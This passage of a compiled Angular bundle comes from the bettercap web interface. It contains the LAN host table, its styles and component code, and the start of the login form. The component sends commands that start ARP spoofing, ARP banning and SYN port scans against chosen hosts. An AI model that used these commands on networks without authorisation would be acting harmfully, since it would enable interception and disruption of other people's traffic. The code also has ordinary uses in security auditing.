ngbDropdown [open]=\"visibleMenu == host.mac + 'mac'\">\n            <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == host.mac + 'mac' ? null : host.mac + 'mac')\">\n              {{ host.mac | uppercase }}\n            </button>\n            <div ngbDropdownMenu class=\"menu-dropdown\">\n              <ul>\n                <li>\n                  <a (click)=\"visibleMenu = null; clipboard.copy(host.mac.toUpperCase())\">Copy</a>\n                </li>\n                <li>\n                  <a (click)=\"visibleMenu = null; setAlias(host)\">Set Alias</a>\n                </li>\n              </ul>\n            </div>\n          </div>\n        </td>\n        <td [class.empty]=\"!host.hostname && !host.alias\">\n          {{ host.hostname }}\n          \n          <span *ngIf=\"host.alias\" (click)=\"setAlias(host)\" class=\"badge badge-pill badge-secondary\" style=\"cursor: pointer\">\n            {{ host.alias }}\n          </span>\n        </td>\n        <td [class.empty]=\"!host.vendor\">{{ host.vendor ? host.vendor : 'unknown' }}</td>\n        <td [class.empty]=\"!host.sent\" class=\"nowrap\">{{ host.sent | size }}</td>\n        <td [class.empty]=\"!host.received\" class=\"nowrap\">{{ host.received | size }}</td>\n        <td class=\"time\">{{ host.last_seen | date: 'HH:mm:ss'}}</td>\n        <td class=\"metas nowrap\">\n\n          <span *ngIf=\"host.mac == iface.mac\" class=\"badge badge-secondary btn-tiny\">interface</span>\n          <span *ngIf=\"host.mac == gateway.mac\" class=\"badge badge-secondary btn-tiny\">gateway</span>\n\n          <span *ngFor=\"let group of groupMetas(host.meta.values) | keyvalue\" class=\"btn-group drop-left\">\n\n            <div ngbDropdown [open]=\"visibleMeta == host.mac+group.key\" placement=\"left\">\n              <button ngbDropdownToggle \n                class=\"btn btn-sm badge badge-warning btn-action drop-small btn-tiny\"\n                [class.badge-danger]=\"group.key == 'PORTS'\"\n                (click)=\"visibleMeta = (visibleMeta == host.mac+group.key ? null : host.mac+group.key)\">\n                {{ group.key }}\n              </button>\n\n              <div ngbDropdownMenu class=\"menu-dropdown\">\n                <table class=\"table table-sm table-dark\">\n                  <tbody>\n                    <ng-container *ngIf=\"group.key == 'PORTS'\">\n                      <tr *ngFor=\"let port of host.meta.values.ports | keyvalue\">\n                        <td>{{ port.value.port }}</td>\n                        <td [class.empty]=\"port.value.service == ''\">{{ port.value.service ? port.value.service : '?' }}</td>\n                        <td class=\"text-muted\">{{ port.value.proto }}</td>\n                        <td [class.empty]=\"port.value.banner == ''\">{{ port.value.banner ? port.value.banner : 'no banner' }}</td>\n                      </tr>\n                    </ng-container>\n\n                    <ng-container *ngIf=\"group.key != 'PORTS'\">\n                      <tr *ngFor=\"let item of group.value | keyvalue\">\n                        <th>{{ item.key == undefined || item.key === 'undefined' ? '' : item.key }}</th>\n                        <td>{{ item.value }}</td>\n                      </tr>\n                    </ng-container>\n                  </tbody>\n                </table>\n              </div>\n\n            </div>\n\n          </span>\n\n        </td>\n      </tr>\n    </tbody>\n  </table>\n</div>\n\n<div id=\"scannerModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"scannerModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\" id=\"scannerModalTitle\">\n          <h5>Select Ports</h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doPortScan()\">\n          <div class=\"form-group row\">\n            <label for=\"scanIP\" class=\"col-sm-1 col-form-label\">IP</label>\n            <div class=\"col-sm\">\n              <input type=\"text\" class=\"form-control param-input\" id=\"scanIP\" value=\"\">\n            </div>\n          </div>\n          <div class=\"form-group row\">\n            <label for=\"startPort\" class=\"col-sm-1 col-form-label\">Start</label>\n            <div class=\"col-sm\">\n              <input type=\"number\" min=\"1\" max=\"65535\" class=\"form-control param-input\" id=\"startPort\" value=\"1\">\n            </div>\n            <label for=\"endPort\" class=\"col-sm-1 col-form-label\">End</label>\n            <div class=\"col-sm\">\n              <input type=\"number\" min=\"1\" max=\"65535\" class=\"form-control param-input\" id=\"endPort\" value=\"1000\">\n            </div>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-dark\">Scan</button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>\n\n<div id=\"inputModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"inputModalTitle\">\n  <div class=\"modal-dialog\" role=\"document\">\n    <div class=\"modal-content\">\n      <div class=\"modal-header\">\n        <div class=\"modal-title\">\n          <h5 id=\"inputModalTitle\"></h5>\n        </div>\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\n          <span aria-hidden=\"true\">&times;</span>\n        </button>\n      </div>\n      <div class=\"modal-body\">\n        <form (ngSubmit)=\"doSetAlias()\">\n          <div class=\"form-group row\">\n            <div class=\"col\">\n              <input type=\"text\" class=\"form-control param-input\" id=\"in\" value=\"\">\n              <input type=\"hidden\" id=\"inhost\" value=\"\">\n            </div>\n          </div>\n          <div class=\"text-right\">\n            <button type=\"submit\" class=\"btn btn-dark\">Ok</button>\n          </div>\n        </form>\n      </div>\n    </div>\n  </div>\n</div>\n"

/***/ }),

/***/ "./src/app/components/lan-table/lan-table.component.scss":
/*!***************************************************************!*\
  !*** ./src/app/components/lan-table/lan-table.component.scss ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".paused:after {\n  font-family: \"Font Awesome 5 Free\";\n  font-weight: 900;\n  content: \"\\f04c\";\n  position: absolute;\n  font-size: 400px;\n  top: 50%;\n  left: 50%;\n  -webkit-transform: translate(-50%, -50%);\n          transform: translate(-50%, -50%);\n  opacity: 0.02;\n  color: white;\n  z-index: 1000;\n  pointer-events: none;\n}\n\ndiv.table-responsive {\n  min-height: 600px;\n  overflow: initial;\n}\n\n.table .table {\n  background-color: #313539;\n}\n\ndiv.table-dropdown {\n  z-index: 1000;\n  position: absolute;\n  right: 0;\n  padding: 5px;\n  border: 1px solid #212529;\n  border-radius: 3px;\n  background-color: #313539;\n  display: table;\n  font-size: 0.8rem;\n}\n\ndiv.menu-dropdown {\n  z-index: 99999;\n  padding: 5px;\n  border: 1px solid #212529;\n  border-radius: 3px;\n  background-color: #313539;\n  font-size: 0.8rem;\n}\n\ndiv.menu-dropdown ul li {\n  padding: 5px;\n  cursor: pointer;\n}\n\ndiv.menu-dropdown ul li:hover {\n  background-color: #414549;\n}\n\ndiv.menu-dropdown ul li a {\n  color: white !important;\n  width: 100% !important;\n  display: block;\n  cursor: pointer;\n}\n\ndiv.menu-dropdown ul li a:hover {\n  text-decoration: none;\n}\n\n.drop-left {\n  right: auto;\n  left: 0;\n}\n\ntr.alive {\n  background-color: #313539;\n}\n\ntr.alive td.time {\n  font-weight: bold;\n}\n\ntd.nowrap,\nth.nowrap,\ntr.nowrap {\n  white-space: nowrap;\n}\n\ntable.table-dark tbody tr:hover {\n  background-color: rgba(38, 45, 53, 0.95);\n}\n\ntd.metas .badge {\n  margin-left: 5px;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvbGFuLXRhYmxlL2xhbi10YWJsZS5jb21wb25lbnQuc2NzcyIsInNyYy9hcHAvY29tcG9uZW50cy9sYW4tdGFibGUvbGFuLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwiL2hvbWUvZXZpbHNvY2tldC9MYWIvYmV0dGVyY2FwL3VpL3N0ZGluIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBO0VBQ0ksa0NBQUE7RUFDQSxnQkFBQTtFQUNBLGdCQUFBO0VBQ0Esa0JBQUE7RUFDQSxnQkFBQTtFQUNBLFFBQUE7RUFDQSxTQUFBO0VBQ0Esd0NBQUE7VUFBQSxnQ0FBQTtFQUNBLGFBQUE7RUFDQSxZQUFBO0VBQ0EsYUFBQTtFQUNBLG9CQUFBO0FDQ0o7O0FERUE7RUFDSSxpQkFBQTtFQUNBLGlCQUFBO0FDQ0o7O0FERUE7RUFDSSx5QkFBQTtBQ0NKOztBREVBO0VBQ0ksYUFBQTtFQUNBLGtCQUFBO0VBQ0EsUUFBQTtFQUNBLFlBQUE7RUFDQSx5QkFBQTtFQUNBLGtCQUFBO0VBQ0EseUJBQUE7RUFDQSxjQUFBO0VBQ0EsaUJBQUE7QUNDSjs7QURFQTtFQUNJLGNBQUE7RUFDQSxZQUFBO0VBQ0EseUJBQUE7RUFDQSxrQkFBQTtFQUNBLHlCQUFBO0VBQ0EsaUJBQUE7QUNDSjs7QURFUTtFQUNJLFlBQUE7RUFDQSxlQUFBO0FDQVo7O0FEQ1k7RUFDSSx5QkFBQTtBQ0NoQjs7QURDWTtFQUNJLHVCQUFBO0VBQ0Esc0JBQUE7RUFDQSxjQUFBO0VBQ0EsZUFBQTtBQ0NoQjs7QURBZ0I7RUFDSSxxQkFBQTtBQ0VwQjs7QURLQTtFQUNJLFdBQUE7RUFDQSxPQUFBO0FDRko7O0FES0E7RUFDSSx5QkFBQTtBQ0ZKOztBREdJO0VBQ0ksaUJBQUE7QUNEUjs7QURLQTs7O0VBR0ksbUJBQUE7QUNGSjs7QURPUTtFQUNJLHdDQUFBO0FDSlo7O0FDOUVJO0VBQ0ksZ0JBQUE7QURpRlIiLCJmaWxlIjoic3JjL2FwcC9jb21wb25lbnRzL2xhbi10YWJsZS9sYW4tdGFibGUuY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyIucGF1c2VkOmFmdGVyIHtcbiAgICBmb250LWZhbWlseTogJ0ZvbnQgQXdlc29tZSA1IEZyZWUnO1xuICAgIGZvbnQtd2VpZ2h0OiA5MDA7XG4gICAgY29udGVudDogXCJcXGYwNGNcIjsgXG4gICAgcG9zaXRpb246IGFic29sdXRlO1xuICAgIGZvbnQtc2l6ZTogNDAwcHg7XG4gICAgdG9wOiA1MCU7XG4gICAgbGVmdDogNTAlO1xuICAgIHRyYW5zZm9ybTogdHJhbnNsYXRlKC01MCUsIC01MCUpO1xuICAgIG9wYWNpdHk6IC4wMjtcbiAgICBjb2xvcjogd2hpdGU7XG4gICAgei1pbmRleDogMTAwMDtcbiAgICBwb2ludGVyLWV2ZW50czogbm9uZTtcbn1cblxuZGl2LnRhYmxlLXJlc3BvbnNpdmUge1xuICAgIG1pbi1oZWlnaHQ6IDYwMHB4O1xuICAgIG92ZXJmbG93OiBpbml0aWFsO1xufVxuXG4udGFibGUgLnRhYmxlIHtcbiAgICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzEzNTM5O1xufVxuXG5kaXYudGFibGUtZHJvcGRvd24ge1xuICAgIHotaW5kZXg6IDEwMDA7XG4gICAgcG9zaXRpb246IGFic29sdXRlO1xuICAgIHJpZ2h0OiAwO1xuICAgIHBhZGRpbmc6IDVweDtcbiAgICBib3JkZXI6IDFweCBzb2xpZCAjMjEyNTI5O1xuICAgIGJvcmRlci1yYWRpdXM6IDNweDtcbiAgICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzEzNTM5O1xuICAgIGRpc3BsYXk6IHRhYmxlO1xuICAgIGZvbnQtc2l6ZTogLjhyZW07XG59XG5cbmRpdi5tZW51LWRyb3Bkb3duIHtcbiAgICB6LWluZGV4OiA5OTk5OTtcbiAgICBwYWRkaW5nOiA1cHg7XG4gICAgYm9yZGVyOiAxcHggc29saWQgIzIxMjUyOTtcbiAgICBib3JkZXItcmFkaXVzOiAzcHg7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcbiAgICBmb250LXNpemU6IC44cmVtO1xuXG4gICAgdWwge1xuICAgICAgICBsaSB7XG4gICAgICAgICAgICBwYWRkaW5nOiA1cHg7XG4gICAgICAgICAgICBjdXJzb3I6IHBvaW50ZXI7XG4gICAgICAgICAgICAmOmhvdmVyIHtcbiAgICAgICAgICAgICAgICBiYWNrZ3JvdW5kLWNvbG9yOiAjNDE0NTQ5O1xuICAgICAgICAgICAgfVxuICAgICAgICAgICAgYSB7XG4gICAgICAgICAgICAgICAgY29sb3I6IHdoaXRlICFpbXBvcnRhbnQ7XG4gICAgICAgICAgICAgICAgd2lkdGg6IDEwMCUgIWltcG9ydGFudDtcbiAgICAgICAgICAgICAgICBkaXNwbGF5OiBibG9jaztcbiAgICAgICAgICAgICAgICBjdXJzb3I6IHBvaW50ZXI7XG4gICAgICAgICAgICAgICAgJjpob3ZlciB7XG4gICAgICAgICAgICAgICAgICAgIHRleHQtZGVjb3JhdGlvbjogbm9uZTtcbiAgICAgICAgICAgICAgICB9XG4gICAgICAgICAgICB9XG4gICAgICAgIH1cbiAgICB9XG59XG5cbi5kcm9wLWxlZnQge1xuICAgIHJpZ2h0OiBhdXRvO1xuICAgIGxlZnQ6IDA7XG59XG5cbnRyLmFsaXZlIHtcbiAgICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzEzNTM5O1xuICAgIHRkLnRpbWUge1xuICAgICAgICBmb250LXdlaWdodDogYm9sZDsgXG4gICAgfVxufVxuXG50ZC5ub3dyYXAsXG50aC5ub3dyYXAsXG50ci5ub3dyYXAge1xuICAgIHdoaXRlLXNwYWNlOiBub3dyYXA7XG59XG5cbnRhYmxlLnRhYmxlLWRhcmsge1xuICAgIHRib2R5IHtcbiAgICAgICAgdHI6aG92ZXIge1xuICAgICAgICAgICAgYmFja2dyb3VuZC1jb2xvcjogcmdiYSgzOCwgNDUsIDUzLCAwLjk1KTtcbiAgICAgICAgfVxuICAgIH1cbn1cbiIsIi5wYXVzZWQ6YWZ0ZXIge1xuICBmb250LWZhbWlseTogXCJGb250IEF3ZXNvbWUgNSBGcmVlXCI7XG4gIGZvbnQtd2VpZ2h0OiA5MDA7XG4gIGNvbnRlbnQ6IFwiXFxmMDRjXCI7XG4gIHBvc2l0aW9uOiBhYnNvbHV0ZTtcbiAgZm9udC1zaXplOiA0MDBweDtcbiAgdG9wOiA1MCU7XG4gIGxlZnQ6IDUwJTtcbiAgdHJhbnNmb3JtOiB0cmFuc2xhdGUoLTUwJSwgLTUwJSk7XG4gIG9wYWNpdHk6IDAuMDI7XG4gIGNvbG9yOiB3aGl0ZTtcbiAgei1pbmRleDogMTAwMDtcbiAgcG9pbnRlci1ldmVudHM6IG5vbmU7XG59XG5cbmRpdi50YWJsZS1yZXNwb25zaXZlIHtcbiAgbWluLWhlaWdodDogNjAwcHg7XG4gIG92ZXJmbG93OiBpbml0aWFsO1xufVxuXG4udGFibGUgLnRhYmxlIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcbn1cblxuZGl2LnRhYmxlLWRyb3Bkb3duIHtcbiAgei1pbmRleDogMTAwMDtcbiAgcG9zaXRpb246IGFic29sdXRlO1xuICByaWdodDogMDtcbiAgcGFkZGluZzogNXB4O1xuICBib3JkZXI6IDFweCBzb2xpZCAjMjEyNTI5O1xuICBib3JkZXItcmFkaXVzOiAzcHg7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMTM1Mzk7XG4gIGRpc3BsYXk6IHRhYmxlO1xuICBmb250LXNpemU6IDAuOHJlbTtcbn1cblxuZGl2Lm1lbnUtZHJvcGRvd24ge1xuICB6LWluZGV4OiA5OTk5OTtcbiAgcGFkZGluZzogNXB4O1xuICBib3JkZXI6IDFweCBzb2xpZCAjMjEyNTI5O1xuICBib3JkZXItcmFkaXVzOiAzcHg7XG4gIGJhY2tncm91bmQtY29sb3I6ICMzMTM1Mzk7XG4gIGZvbnQtc2l6ZTogMC44cmVtO1xufVxuZGl2Lm1lbnUtZHJvcGRvd24gdWwgbGkge1xuICBwYWRkaW5nOiA1cHg7XG4gIGN1cnNvcjogcG9pbnRlcjtcbn1cbmRpdi5tZW51LWRyb3Bkb3duIHVsIGxpOmhvdmVyIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzQxNDU0OTtcbn1cbmRpdi5tZW51LWRyb3Bkb3duIHVsIGxpIGEge1xuICBjb2xvcjogd2hpdGUgIWltcG9ydGFudDtcbiAgd2lkdGg6IDEwMCUgIWltcG9ydGFudDtcbiAgZGlzcGxheTogYmxvY2s7XG4gIGN1cnNvcjogcG9pbnRlcjtcbn1cbmRpdi5tZW51LWRyb3Bkb3duIHVsIGxpIGE6aG92ZXIge1xuICB0ZXh0LWRlY29yYXRpb246IG5vbmU7XG59XG5cbi5kcm9wLWxlZnQge1xuICByaWdodDogYXV0bztcbiAgbGVmdDogMDtcbn1cblxudHIuYWxpdmUge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzEzNTM5O1xufVxudHIuYWxpdmUgdGQudGltZSB7XG4gIGZvbnQtd2VpZ2h0OiBib2xkO1xufVxuXG50ZC5ub3dyYXAsXG50aC5ub3dyYXAsXG50ci5ub3dyYXAge1xuICB3aGl0ZS1zcGFjZTogbm93cmFwO1xufVxuXG50YWJsZS50YWJsZS1kYXJrIHRib2R5IHRyOmhvdmVyIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogcmdiYSgzOCwgNDUsIDUzLCAwLjk1KTtcbn1cblxudGQubWV0YXMgLmJhZGdlIHtcbiAgbWFyZ2luLWxlZnQ6IDVweDtcbn0iLCJAaW1wb3J0IFwidGFibGVzXCI7XG5cbnRkLm1ldGFzIHtcbiAgICAuYmFkZ2Uge1xuICAgICAgICBtYXJnaW4tbGVmdDogNXB4O1xuICAgIH1cbn1cbiJdfQ== */"

/***/ }),

/***/ "./src/app/components/lan-table/lan-table.component.ts":
/*!*************************************************************!*\
  !*** ./src/app/components/lan-table/lan-table.component.ts ***!
  \*************************************************************/
/*! exports provided: LanTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "LanTableComponent", function() { return LanTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var LanTableComponent = /** @class */ (function () {
    function LanTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.hosts = [];
        this.isSpoofing = false;
        this.viewSpoof = false;
        this.spoofList = {};
        this.spoofOpts = {
            targets: '',
            whitelist: '',
            fullduplex: false,
            internal: false,
            ban: false
        };
        this.scanState = {
            scanning: [],
            progress: 0.0
        };
        this.visibleMeta = null;
        this.visibleMenu = null;
        this.sort = { field: 'ipv4', type: 'ip', direction: 'desc' };
        this.update(this.api.session);
    }
    LanTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.hosts, event);
        });
    };
    LanTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    LanTableComponent.prototype.isSpoofed = function (host) {
        return (host.ipv4 in this.spoofList);
    };
    LanTableComponent.prototype.updateSpoofOpts = function () {
        this.spoofOpts.targets = Object.keys(this.spoofList).join(', ');
    };
    LanTableComponent.prototype.resetSpoofOpts = function () {
        this.spoofOpts = {
            targets: this.api.session.env.data['arp.spoof.targets'],
            whitelist: this.api.session.env.data['arp.spoof.whitelist'],
            fullduplex: this.api.session.env.data['arp.spoof.fullduplex'].toLowerCase() == 'true',
            internal: this.api.session.env.data['arp.spoof.internal'].toLowerCase() == 'true',
            ban: false
        };
    };
    LanTableComponent.prototype.hideSpoofMenu = function () {
        this.viewSpoof = false;
        this.resetSpoofOpts();
    };
    LanTableComponent.prototype.showSpoofMenuFor = function (host, add) {
        if (add)
            this.spoofList[host.ipv4] = true;
        else
            delete this.spoofList[host.ipv4];
        this.updateSpoofOpts();
        this.visibleMenu = null;
        this.viewSpoof = true;
    };
    LanTableComponent.prototype.updateSpoofingList = function () {
        var newSpoofList = this.spoofList;
        $('.spoof-toggle').each(function (i, toggle) {
            var $toggle = $(toggle);
            var ip = $toggle.attr('data-ip');
            if ($toggle.is(':checked')) {
                newSpoofList[ip] = true;
            }
            else {
                delete newSpoofList[ip];
            }
        });
        this.spoofList = newSpoofList;
        this.updateSpoofOpts();
    };
    LanTableComponent.prototype.onSpoofStart = function () {
        if (this.isSpoofing && !confirm("This will unspoof the current targets, set the new parameters and restart the module. Continue?"))
            return;
        this.api.cmd('set arp.spoof.targets ' + (this.spoofOpts.targets == "" ? '""' : this.spoofOpts.targets));
        this.api.cmd('set arp.spoof.whitelist ' + (this.spoofOpts.whitelist == "" ? '""' : this.spoofOpts.whitelist));
        this.api.cmd('set arp.spoof.fullduplex ' + this.spoofOpts.fullduplex);
        this.api.cmd('set arp.spoof.internal ' + this.spoofOpts.internal);
        var onCmd = this.spoofOpts.ban ? 'arp.ban on' : 'arp.spoof on';
        if (this.isSpoofing) {
            this.api.cmd('arp.spoof off; ' + onCmd);
        }
        else {
            this.api.cmd(onCmd);
        }
        this.viewSpoof = false;
        this.resetSpoofOpts();
    };
    LanTableComponent.prototype.update = function (session) {
        var ipRe = /^(?=.*[^\.]$)((25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.?){4}$/;
        var spoofing = this.api.session.env.data['arp.spoof.targets']
            // split by comma and trim spaces
            .split(',')
            .map(function (s) { return s.trim(); })
            // remove empty elements
            .filter(function (s) { return s.length; });
        this.isSpoofing = this.api.module('arp.spoof').running;
        this.scanState = this.api.module('syn.scan').state;
        // freeze the interface while the user is doing something
        if (this.viewSpoof || $('.menu-dropdown').is(':visible'))
            return;
        this.resetSpoofOpts();
        this.spoofList = {};
        // if there are elements that are not IP addresses, it means the user
        // has set the variable manually, which overrides the UI spoof list.
        for (var i_1 = 0; i_1 < spoofing.length; i_1++) {
            if (ipRe.test(spoofing[i_1])) {
                this.spoofList[spoofing[i_1]] = true;
            }
            else {
                this.spoofList = {};
                break;
            }
        }
        this.iface = session.interface;
        this.gateway = session.gateway;
        this.hosts = [];
        // if we `this.hosts` = session.lan['hosts'], pushing
        // to this.hosts will also push to the session object
        // duplicating the iface and gateway.
        for (var i = 0; i < session.lan['hosts'].length; i++) {
            var host = session.lan['hosts'][i];
            // get traffic details for this host
            var sent = 0, received = 0;
            if (host.ipv4 in session.packets.traffic) {
                var traffic = session.packets.traffic[host.ipv4];
                sent = traffic.sent;
                received = traffic.received;
            }
            host.sent = sent;
            host.received = received;
            this.hosts.push(host);
        }
        if (this.iface.mac == this.gateway.mac) {
            this.hosts.push(this.iface);
        }
        else {
            this.hosts.push(this.iface);
            this.hosts.push(this.gateway);
        }
        this.sortService.sort(this.hosts, this.sort);
    };
    LanTableComponent.prototype.setAlias = function (host) {
        $('#in').val(host.alias);
        $('#inhost').val(host.mac);
        $('#inputModalTitle').html('Set alias for ' + host.mac);
        $('#inputModal').modal('show');
    };
    LanTableComponent.prototype.doSetAlias = function () {
        $('#inputModal').modal('hide');
        var mac = $('#inhost').val();
        var alias = $('#in').val();
        if (alias.trim() == "")
            alias = '""';
        this.api.cmd("alias " + mac + " " + alias);
    };
    LanTableComponent.prototype.showScannerModal = function (host) {
        $('#scanIP').val(host.ipv4);
        $('#startPort').val('1');
        $('#endPort').val('10000');
        $('#scannerModal').modal('show');
    };
    LanTableComponent.prototype.doPortScan = function () {
        var ip = $('#scanIP').val();
        var startPort = $('#startPort').val();
        var endPort = $('#endPort').val();
        $('#scannerModal').modal('hide');
        this.api.cmd("syn.scan " + ip + " " + startPort + " " + endPort);
    };
    LanTableComponent.prototype.groupMetas = function (metas) {
        var grouped = {};
        for (var name_1 in metas) {
            var parts = name_1.split(':'), group = parts[0].toUpperCase(), sub = parts[1];
            if (group in grouped) {
                grouped[group][sub] = metas[name_1];
            }
            else {
                grouped[group] = {};
                grouped[group][sub] = metas[name_1];
            }
        }
        // console.log("grouped", grouped);
        return grouped;
    };
    LanTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-lan-table',
            template: __webpack_require__(/*! ./lan-table.component.html */ "./src/app/components/lan-table/lan-table.component.html"),
            styles: [__webpack_require__(/*! ./lan-table.component.scss */ "./src/app/components/lan-table/lan-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__["ClipboardService"]])
    ], LanTableComponent);
    return LanTableComponent;
}());



/***/ }),

/***/ "./src/app/components/login/login.component.html":
/*!*******************************************************!*\
  !*** ./src/app/components/login/login.component.html ***!
  \*******************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<form [formGroup]=\"loginForm\" (ngSubmit)=\"onSubmit()\" class=\"form-signin shadow-lg p-3 mb-5 bg-white rounded\">\n  <img [src]=\"'./assets/images/logo.png'\" width=\"150px\" alt=\"bettercap - Logo\" class=\"img-responsive\">\n  <div style=\"text-align: center; margin-top: 15px\">\n    <small>bettercap {{ env.name }} v{{ env.version }} | requires bettercap v{{ env.requires }}</small>\n  </div>\n\n  <hr/>\n\n  <ngb-alert *ngIf=\"error && error.status == 401 && submitted\" type=\"danger\" (close)=\"error = submitted = false\">\n    {{error.status}} {{error.statusText}}: wrong credentials.\n  </ngb-alert>\n  <ngb-alert *ngIf=\"error && error.status == 666 && submitted\" type=\"danger\" (close)=\"error = submitted = false\">\n    {{ error.error }}\n  </ngb-alert>\n\n  <div class=\"form-group\">\n    <label for=\"username\">Username</label>\n    <input type=\"text\" formControlName=\"username\" id=\"username\" class=\"form-control\" autofocus>\n    <ngb-alert *ngIf=\"submitted && form.username.errors && form.username.errors.required\" type=\"danger\">\n      Username required.\n    </ngb-alert>\n  </div>\n  \n  <div class=\"form-group\">\n    <label for=\"password\">Password</label>\n    <input type=\"password\" formControlName=\"password\" id=\"password\" class=\"form-control\">\n    <ngb-alert *ngIf=\"submitted && form.password.errors && form.password.errors.required\" type=\"danger\">\n      Password required.\n    </ngb-alert>\n  </div>\n\n  <div class=\"form-group\">\n    <label for=\"url\">API URL</label>\n    <input type=\"text\" formControlName=\"url\" id=\"url\" class=\"form-control\" required>\n    <ngb-alert *ngIf=\"submitted && error && error.status === 0\" type=\"danger\" (close)=\"error = submitted = false\">\n      Can't connect to {{ api.settings.URL() }}\n    </ngb-alert>\n  </div>\n\n  <button class=\"btn btn-dark btn-lg btn-block\">Login</button>\n</form>\n"

/***/ }),

/***/ "./src/app/components/login/login.component.scss":
/*!*******************************************************!*\
  !*** ./src/app/components/login/login.component.scss ***!
  \*******************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".form-signin {\n  width: 100%;\n  max-width: 500px;\n  padding: 15px;\n  position: absolute;\n  top: 50%;\n  left: 50%;\n  -webkit-transform: translate(-50%, -50%);\n          transform: translate(-50%, -50%);\n  background-color: white;\n}\n\n.form-signin .form-control:focus {\n  z-index: 2;\n}\n\n.form-signin input[type=text] {\n  margin-bottom: -1px;\n  border-bottom-right-radius: 0;\n  border-bottom-left-radius: 0;\n}\n\n.form-signin input[type=password] {\n  margin-bottom: 10px;\n  border-top-left-radius: 0;\n  border-top-right-radius: 0;\n}\n/*# 